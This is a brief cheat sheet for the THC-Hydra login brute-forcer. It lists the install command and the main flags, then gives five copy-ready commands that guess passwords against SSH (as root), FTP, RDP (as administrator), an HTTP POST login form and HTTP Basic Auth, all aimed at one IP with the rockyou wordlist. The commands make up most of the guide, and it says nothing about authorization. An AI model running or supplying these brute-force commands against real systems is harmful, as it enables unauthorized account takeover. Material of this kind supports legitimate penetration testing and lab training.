# Hydra (THC-Hydra) — Complete Guide

- **Official Link**: https://github.com/vanhauser-thc/thc-hydra
- **Category**: Fast Parallelized Network Login Brute-Forcer
- **Install**: `sudo apt install hydra`

---

## Key Flags
- `-l <user>` / `-L <userlist>`: Single username or file of usernames
- `-p <pass>` / `-P <passlist>`: Single password or password wordlist
- `-C <file>`: Colon-separated `user:pass` combo list
- `-t <tasks>`: Number of parallel connections (keep low like `4` for SSH to avoid drops)
- `-s <port>`: Custom non-default port
- `-f` / `-F`: Stop on first valid login found (per target / globally)
- `-V`: Verbose (show every username/password attempt)

---

## Real-World Usage Examples
```bash
# 1. SSH password brute-force
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.10 -t 4 -f

# 2. FTP login brute-force using user & pass lists
hydra -L users.txt -P passwords.txt ftp://10.10.10.10 -f -V

# 3. RDP brute-force
hydra -l administrator -P rockyou.txt rdp://10.10.10.10

# 4. HTTP POST Form brute-force
# Syntax: "<path>:<post_body_with_^USER^_and_^PASS^>:<failure_string>"
hydra -l admin -P rockyou.txt 10.10.10.10 http-post-form "/login.php:username=^USER^&password=^PASS^:Invalid username or password"

# 5. HTTP Basic Auth on custom port 8080
hydra -l admin -P rockyou.txt -s 8080 10.10.10.10 http-get /admin
```
